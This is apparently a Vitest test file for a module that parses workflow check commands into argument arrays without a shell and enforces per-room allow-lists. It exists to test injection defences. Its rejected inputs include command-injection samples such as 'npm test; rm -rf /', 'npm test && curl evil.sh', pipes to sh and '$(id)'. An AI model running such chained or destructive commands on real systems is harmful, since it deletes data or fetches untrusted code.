import { describe, expect, it } from 'vitest';
import {
  MAX_CHECK_COMMANDS_PER_ROOM,
  allowedCheckCommands,
  checkCommandProblem,
  isCheckCommandMap,
  parseCheckCommand,
  resolveCheckCommand,
  storedCheckCommands,
  tailOf,
  withCheckCommands,
} from './workflowCheck';

describe('parseCheckCommand: an argument array, never a shell', () => {
  it('splits plain words into a program and arguments', () => {
    expect(parseCheckCommand('npm run test:unit -- --run')).toEqual({
      ok: true,
      file: 'npm',
      args: ['run', 'test:unit', '--', '--run'],
      text: 'npm run test:unit -- --run',
    });
    expect(parseCheckCommand('  vitest   run  ./src/a.test.ts ')).toMatchObject({
      ok: true,
      file: 'vitest',
      args: ['run', './src/a.test.ts'],
    });
    expect(parseCheckCommand('cargo test --workspace')).toMatchObject({ ok: true, file: 'cargo' });
  });

  it.each([
    'npm test; rm -rf /',
    'npm test && curl evil.sh',
    'npm test | sh',
    'npm test > out.txt',
    'npm test < in.txt',
    'npm test `id`',
    'npm test $(id)',
    'npm test ${HOME}',
    'npm "test"',
    "npm 'test'",
    'npm test\nrm x',
    'npm test & calc',
    'npm test ^& calc',
    'npm test %PATH%!',
    'npm test *',
    'npm test ~',
    'npm test (x)',
    'C:\\tools\\npm test',
  ])('refuses %j: it has a character only a shell understands', (bad) => {
    expect(parseCheckCommand(bad)).toMatchObject({ ok: false });
  });

  it('refuses an empty command, a flag as the program, and over-long or over-wordy commands', () => {
    expect(parseCheckCommand('')).toMatchObject({ ok: false });
    expect(parseCheckCommand('   ')).toMatchObject({ ok: false });
    expect(parseCheckCommand('--version')).toMatchObject({ ok: false });
    expect(parseCheckCommand('a '.repeat(150))).toMatchObject({ ok: false });
    expect(
      parseCheckCommand(Array.from({ length: 30 }, (_, i) => `w${i}`).join(' ')),
    ).toMatchObject({ ok: false });
  });
});

describe("the allow-list is seeded from the room's test command", () => {
  const settings = {
    testCommand: 'npm test',
    checkCommands: { 'C:/proj': ['npm run lint', 'npm  test', ''], 'C:/other': ['make check'] },
  };

  it("lists the test command first, then the owner's additions, without duplicates or blanks", () => {
    expect(allowedCheckCommands(settings, 'C:/proj')).toEqual(['npm test', 'npm run lint']);
    expect(allowedCheckCommands(settings, 'c:\\proj\\')).toEqual(['npm test', 'npm run lint']);
    expect(allowedCheckCommands(settings, 'C:/nowhere')).toEqual(['npm test']);
    expect(allowedCheckCommands({ ...settings, testCommand: '' }, 'C:/other')).toEqual([
      'make check',
    ]);
    expect(allowedCheckCommands({ checkCommands: {}, testCommand: '' }, 'C:/x')).toEqual([]);
  });

  it("a step runs the room's test command when empty, and otherwise only an allowed command (whitespace aside)", () => {
    const allowed = ['npm test', 'npm run lint'];
    expect(resolveCheckCommand('', allowed, 'npm test')).toEqual({ ok: true, command: 'npm test' });
    expect(resolveCheckCommand('npm   run lint', allowed, 'npm test')).toEqual({
      ok: true,
      command: 'npm run lint',
    });
    expect(resolveCheckCommand('npm run build', allowed, 'npm test')).toMatchObject({
      ok: false,
      error: expect.stringMatching(/not in this room/),
    });
    expect(resolveCheckCommand('rm -rf /', allowed, 'npm test')).toMatchObject({ ok: false });
    expect(resolveCheckCommand('', allowed, '')).toMatchObject({
      ok: false,
      error: expect.stringMatching(/no test command/),
    });
    // the test command is allowed even if the user never listed it
    expect(resolveCheckCommand('', [], 'pytest')).toEqual({ ok: true, command: 'pytest' });
  });

  it('validates the settings map', () => {
    expect(isCheckCommandMap({})).toBe(true);
    expect(isCheckCommandMap({ '/a': ['npm test'] })).toBe(true);
    expect(isCheckCommandMap({ '/a': 'npm test' })).toBe(false);
    expect(isCheckCommandMap({ '/a': [1] })).toBe(false);
    expect(isCheckCommandMap({ '': ['x'] })).toBe(false);
    expect(isCheckCommandMap([])).toBe(false);
    expect(isCheckCommandMap({ '/a': ['x\ny'] })).toBe(false);
    expect(isCheckCommandMap({ '/a': Array.from({ length: 21 }, () => 'x') })).toBe(false);
    expect(isCheckCommandMap({ '/a': ['x'.repeat(201)] })).toBe(false);
    expect(isCheckCommandMap(null)).toBe(false);
  });
});

describe('tailOf', () => {
  it('keeps the last N lines, drops colours and CRs, and caps the size', () => {
    const out = Array.from({ length: 100 }, (_, i) => `line ${i + 1}`).join('\n');
    expect(tailOf(out, 3)).toBe('line 98\nline 99\nline 100');
    expect(tailOf('\u001b[31mred\u001b[0m\r\nok\r\n', 5)).toBe('red\nok');
    expect(tailOf('', 5)).toBe('');
    expect(tailOf('x'.repeat(40_000), 5, 100)).toHaveLength(100);
  });
});

describe('editing a room allow-list (the Check editor writes workflows.checkCommands)', () => {
  const map = { 'C:/Rooms/Demo': ['node --version'], 'C:/Rooms/Other': ['npm run lint'] };

  it('reads a room own additions, ignoring case and slash style', () => {
    expect(storedCheckCommands(map, 'c:\\rooms\\demo\\')).toEqual(['node --version']);
    expect(storedCheckCommands(map, 'C:/Rooms/None')).toEqual([]);
  });

  it('adds a command to a room without touching the others, and keeps the key spelling', () => {
    const next = withCheckCommands(map, 'c:\\rooms\\demo', [
      'node --version',
      '  npm   run   build ',
    ]);
    expect(next).toEqual({
      'C:/Rooms/Demo': ['node --version', 'npm run build'],
      'C:/Rooms/Other': ['npm run lint'],
    });
    expect(map['C:/Rooms/Demo']).toEqual(['node --version']);
    expect(isCheckCommandMap(next)).toBe(true);
  });

  it('starts a list for a new room, and removing the last command removes the room', () => {
    expect(withCheckCommands({}, 'C:/New', ['npm test'])).toEqual({ 'C:/New': ['npm test'] });
    expect(withCheckCommands(map, 'C:/Rooms/Demo', [])).toEqual({
      'C:/Rooms/Other': ['npm run lint'],
    });
    expect(withCheckCommands({}, 'C:/New', [])).toEqual({});
  });

  it('drops blanks and duplicates when it writes', () => {
    expect(withCheckCommands({}, 'C:/New', ['npm test', '', 'npm  test', 'npm run build'])).toEqual(
      {
        'C:/New': ['npm test', 'npm run build'],
      },
    );
  });

  it('says why a command cannot be added: shell characters, a duplicate, too many', () => {
    expect(checkCommandProblem([], 'node --version')).toBeNull();
    expect(checkCommandProblem([], 'npm test && rm -rf /')).toMatch(/character a Check cannot run/);
    expect(checkCommandProblem([], '')).toBe('The command is empty.');
    expect(checkCommandProblem(['node --version'], 'node   --version')).toBe(
      'That command is already allowed.',
    );
    const full = Array.from({ length: MAX_CHECK_COMMANDS_PER_ROOM }, (_, i) => `npm run task${i}`);
    expect(checkCommandProblem(full, 'node --version')).toMatch(/at most/);
  });

  it('a command the editor allows is one the runner resolves', () => {
    const list = storedCheckCommands(withCheckCommands({}, 'C:/R', ['node --version']), 'C:/R');
    const allowed = allowedCheckCommands(
      { checkCommands: { 'C:/R': list }, testCommand: '' },
      'C:/R',
    );
    expect(resolveCheckCommand('node --version', allowed, '')).toEqual({
      ok: true,
      command: 'node --version',
    });
  });
});
